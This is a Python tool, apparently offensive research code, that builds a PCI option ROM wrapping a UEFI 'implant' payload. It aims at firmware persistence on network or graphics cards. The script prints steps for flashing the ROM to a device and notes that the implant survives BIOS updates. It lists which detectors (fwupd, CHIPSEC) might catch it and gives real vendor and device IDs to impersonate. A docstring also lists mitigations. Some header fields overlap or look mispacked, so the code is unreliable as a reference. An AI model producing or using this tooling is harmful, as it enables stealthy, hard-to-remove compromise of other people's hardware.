#!/usr/bin/env python3
"""
PCI Option ROM Generator for Supply Chain Persistence

PURPOSE: Generate valid PCI Expansion ROM with embedded UEFI payload
SCOPE: Authorized security research - firmware supply chain implantation
ATTACK VECTOR: Shift payload from BIOS region to Option ROM (NIC/GPU/etc)
PERSISTENCE: Survives BIOS updates (OEMs rarely update Option ROMs)

TECHNIQUES:
1. Generate PCI Expansion ROM header (legacy + UEFI support)
2. Embed UEFI driver/application as EFI Option ROM
3. Calculate proper checksums for ROM validation
4. Support multiple device IDs for flexibility

DETECTION METHODS:
- fwupd scans PCI Option ROMs during updates
- CHIPSEC can enumerate and verify Option ROM signatures
- EDR may monitor unusual PCI device driver loading
- ROM checksum validation at POST

MITIGATION:
- Validate Option ROM signatures at boot
- Use Secure Boot for PCI drivers
- Monitor PCI configuration space modifications
- Employ allowlist for authorized Option ROMs

AUTHOR: Security Research Team
LICENSE: Educational/Research use only - Authorized testing only
"""

import struct
import sys
import argparse
from pathlib import Path
from typing import Optional

# Color output
class Color:
    RED = '\033[31m'
    GREEN = '\033[32m'
    YELLOW = '\033[33m'
    BLUE = '\033[34m'
    RESET = '\033[0m'

def print_banner():
    print()
    print(f"{Color.BLUE}╔═══════════════════════════════════════════════════════╗{Color.RESET}")
    print(f"{Color.BLUE}║  PCI Option ROM Generator - Supply Chain Implant     ║{Color.RESET}")
    print(f"{Color.BLUE}║  [OFFENSIVE RESEARCH - PERSISTENCE MECHANISM]         ║{Color.RESET}")
    print(f"{Color.BLUE}╚═══════════════════════════════════════════════════════╝{Color.RESET}")
    print()

def calculate_checksum(data: bytes) -> int:
    """Calculate 8-bit checksum for Option ROM"""
    total = sum(data)
    return (0x100 - (total & 0xFF)) & 0xFF

def create_legacy_rom_header(size: int) -> bytes:
    """
    Create Legacy PCI Expansion ROM Header
    
    Offset  Size  Description
    0x00    2     0x55AA (ROM signature)
    0x02    1     ROM size in 512-byte blocks
    0x03    3     Entry point (x86 init code or jump)
    0x06    18    Reserved
    0x18    2     Offset to PCI Data Structure
    """
    header = bytearray(0x20)  # 32 bytes minimum
    
    # ROM signature
    header[0:2] = struct.pack('<H', 0xAA55)
    
    # Size in 512-byte blocks
    size_blocks = (size + 511) // 512
    header[2] = size_blocks & 0xFF
    
    # Entry point - simple return (0xCB = retf for x86)
    header[3:6] = b'\xCB\x00\x00'
    
    # Pointer to PCI Data Structure (at offset 0x40)
    header[0x18:0x1A] = struct.pack('<H', 0x40)
    
    return bytes(header)

def create_pci_data_structure(vendor_id: int, device_id: int, 
                              size: int, revision: int = 3) -> bytes:
    """
    Create PCI Data Structure (PCIR)
    
    Offset  Size  Description
    0x00    4     Signature "PCIR"
    0x04    2     Vendor ID
    0x06    2     Device ID
    0x08    2     Device List Pointer (0 if none)
    0x0A    2     PCI Data Structure Length
    0x0C    1     PCI Data Structure Revision
    0x0D    3     Class Code
    0x10    2     Image Length (in 512-byte blocks)
    0x12    2     Vendor ROM Revision
    0x14    1     Code Type (0=x86, 3=EFI)
    0x15    1     Indicator (0x80 = last image)
    0x16    2     Reserved
    """
    pcir = bytearray(0x18)  # 24 bytes
    
    # Signature
    pcir[0:4] = b'PCIR'
    
    # Vendor and Device ID
    pcir[4:6] = struct.pack('<H', vendor_id)
    pcir[6:8] = struct.pack('<H', device_id)
    
    # Device List Pointer (0 = none)
    pcir[8:10] = struct.pack('<H', 0)
    
    # PCIR structure length
    pcir[10:12] = struct.pack('<H', len(pcir))
    
    # Revision
    pcir[12] = revision
    
    # Class code (0x020000 = Ethernet, 0x030000 = VGA)
    pcir[13:16] = b'\x00\x00\x02'  # Network controller
    
    # Image length in 512-byte blocks
    size_blocks = (size + 511) // 512
    pcir[16:18] = struct.pack('<H', size_blocks)
    
    # Vendor ROM revision
    pcir[18:20] = struct.pack('<H', 0x0001)
    
    # Code type (3 = EFI IA32/X64/IPF/ARM)
    pcir[20] = 0x03
    
    # Indicator (0x80 = last image in ROM)
    pcir[21] = 0x80
    
    # Reserved
    pcir[22:24] = b'\x00\x00'
    
    return bytes(pcir)

def create_efi_rom_header(uefi_payload: bytes, machine_type: int = 0x8664) -> bytes:
    """
    Create EFI Option ROM Header (for UEFI systems)
    
    Offset  Size  Description
    0x00    2     0xAA55 (ROM signature)
    0x02    1     ROM size in 512-byte blocks
    0x03    3     EFI initialization size
    0x06    4     EFI signature (0x0EF1)
    0x0A    2     Subsystem (EFI Boot Service Driver = 11)
    0x0C    2     Machine type (0x8664 = x64, 0x014C = x86)
    0x0E    2     Compression type (0 = uncompressed)
    0x10    8     Reserved
    0x18    2     Offset to EFI image
    0x1A    2     Offset to PCIR
    """
    total_size = len(uefi_payload) + 0x200  # Header + padding + payload
    
    header = bytearray(0x40)
    
    # Legacy ROM signature
    header[0:2] = struct.pack('<H', 0xAA55)
    
    # Size in 512-byte blocks
    size_blocks = (total_size + 511) // 512
    header[2] = size_blocks & 0xFF
    
    # EFI initialization size (in 512-byte blocks)
    efi_init_size = (len(uefi_payload) + 511) // 512
    header[3:6] = struct.pack('<I', efi_init_size)[:3]
    
    # EFI signature
    header[6:10] = struct.pack('<I', 0x0EF1)
    
    # Subsystem (11 = EFI Boot Service Driver, 12 = EFI Runtime Driver)
    header[10:12] = struct.pack('<H', 11)
    
    # Machine type
    header[12:14] = struct.pack('<H', machine_type)
    
    # Compression type (0 = uncompressed)
    header[14:16] = struct.pack('<H', 0)
    
    # Reserved
    header[16:24] = b'\x00' * 8
    
    # Offset to EFI image (after headers)
    header[24:26] = struct.pack('<H', 0x80)
    
    # Offset to PCI Data Structure
    header[26:28] = struct.pack('<H', 0x40)
    
    return bytes(header)

def generate_option_rom(uefi_payload_path: Path, output_path: Path,
                       vendor_id: int, device_id: int) -> bool:
    """Generate complete PCI Option ROM with embedded UEFI payload"""
    
    print(f"{Color.BLUE}[*] Loading UEFI payload: {uefi_payload_path}{Color.RESET}")
    
    try:
        with open(uefi_payload_path, 'rb') as f:
            uefi_payload = f.read()
    except Exception as e:
        print(f"{Color.RED}[!] Failed to read payload: {e}{Color.RESET}")
        return False
    
    print(f"{Color.GREEN}[+] Payload loaded: {len(uefi_payload)} bytes{Color.RESET}")
    
    # Calculate total ROM size (must be power of 2 and multiple of 512)
    payload_size = len(uefi_payload)
    header_size = 0x80
    pcir_offset = 0x40
    
    total_size = header_size + payload_size
    # Round up to next 512-byte boundary
    total_size = ((total_size + 511) // 512) * 512
    
    print(f"{Color.BLUE}[*] Total ROM size: {total_size} bytes ({total_size//512} blocks){Color.RESET}")
    
    # Create ROM image
    rom = bytearray(total_size)
    
    # Create and insert EFI ROM header
    efi_header = create_efi_rom_header(uefi_payload)
    rom[0:len(efi_header)] = efi_header
    
    # Create and insert PCI Data Structure at offset 0x40
    pcir = create_pci_data_structure(vendor_id, device_id, total_size)
    rom[pcir_offset:pcir_offset+len(pcir)] = pcir
    
    # Insert UEFI payload at offset 0x80
    rom[header_size:header_size+payload_size] = uefi_payload
    
    # Calculate and set checksum
    rom[len(rom)-1] = calculate_checksum(rom[:-1])
    
    print(f"{Color.YELLOW}[*] Writing Option ROM: {output_path}{Color.RESET}")
    
    try:
        with open(output_path, 'wb') as f:
            f.write(rom)
    except Exception as e:
        print(f"{Color.RED}[!] Failed to write ROM: {e}{Color.RESET}")
        return False
    
    print(f"{Color.GREEN}[+] Option ROM generated successfully{Color.RESET}")
    print(f"    Vendor ID:  0x{vendor_id:04X}")
    print(f"    Device ID:  0x{device_id:04X}")
    print(f"    ROM Size:   {len(rom)} bytes")
    print(f"    Checksum:   0x{rom[-1]:02X}")
    
    print(f"\n{Color.YELLOW}[*] DEPLOYMENT NOTES:{Color.RESET}")
    print(f"    1. Flash this ROM to NIC/GPU Option ROM region")
    print(f"    2. ROM executes during PCI device initialization")
    print(f"    3. Survives BIOS updates (Option ROMs rarely updated)")
    print(f"    4. Trigger: PCI enumeration at boot")
    
    print(f"\n{Color.YELLOW}[!] DETECTION RISK:{Color.RESET}")
    print(f"    - fwupd scans PCI Option ROMs")
    print(f"    - CHIPSEC can enumerate/verify Option ROM signatures")
    print(f"    - Unusual Option ROM on device raises suspicion")
    print(f"    - Boot time may increase slightly")
    
    return True

def main():
    parser = argparse.ArgumentParser(
        description='Generate PCI Option ROM with embedded UEFI payload',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='''
Examples:
  %(prog)s --payload ImplantDxe.efi --output implant.rom --vendor 0x8086 --device 0x1533
  %(prog)s --payload ImplantSmm.efi --output nic_rom.bin --vendor 0x10EC --device 0x8168
  
Common Vendor/Device IDs:
  Intel I210:        --vendor 0x8086 --device 0x1533
  Realtek RTL8168:   --vendor 0x10EC --device 0x8168
  Intel I350:        --vendor 0x8086 --device 0x1521
  Broadcom BCM5720:  --vendor 0x14E4 --device 0x165F
        '''
    )
    
    parser.add_argument('--payload', required=True, help='UEFI payload (.efi file)')
    parser.add_argument('--output', required=True, help='Output Option ROM file')
    parser.add_argument('--vendor', required=True, help='PCI Vendor ID (hex, e.g., 0x8086)')
    parser.add_argument('--device', required=True, help='PCI Device ID (hex, e.g., 0x1533)')
    
    args = parser.parse_args()
    
    print_banner()
    
    # Convert hex strings to integers
    try:
        vendor_id = int(args.vendor, 16) if args.vendor.startswith('0x') else int(args.vendor)
        device_id = int(args.device, 16) if args.device.startswith('0x') else int(args.device)
    except ValueError as e:
        print(f"{Color.RED}[!] Invalid vendor/device ID: {e}{Color.RESET}")
        return 1
    
    payload_path = Path(args.payload)
    output_path = Path(args.output)
    
    if not payload_path.exists():
        print(f"{Color.RED}[!] Payload file not found: {payload_path}{Color.RESET}")
        return 1
    
    if generate_option_rom(payload_path, output_path, vendor_id, device_id):
        return 0
    else:
        return 1

if __name__ == '__main__':
    sys.exit(main())
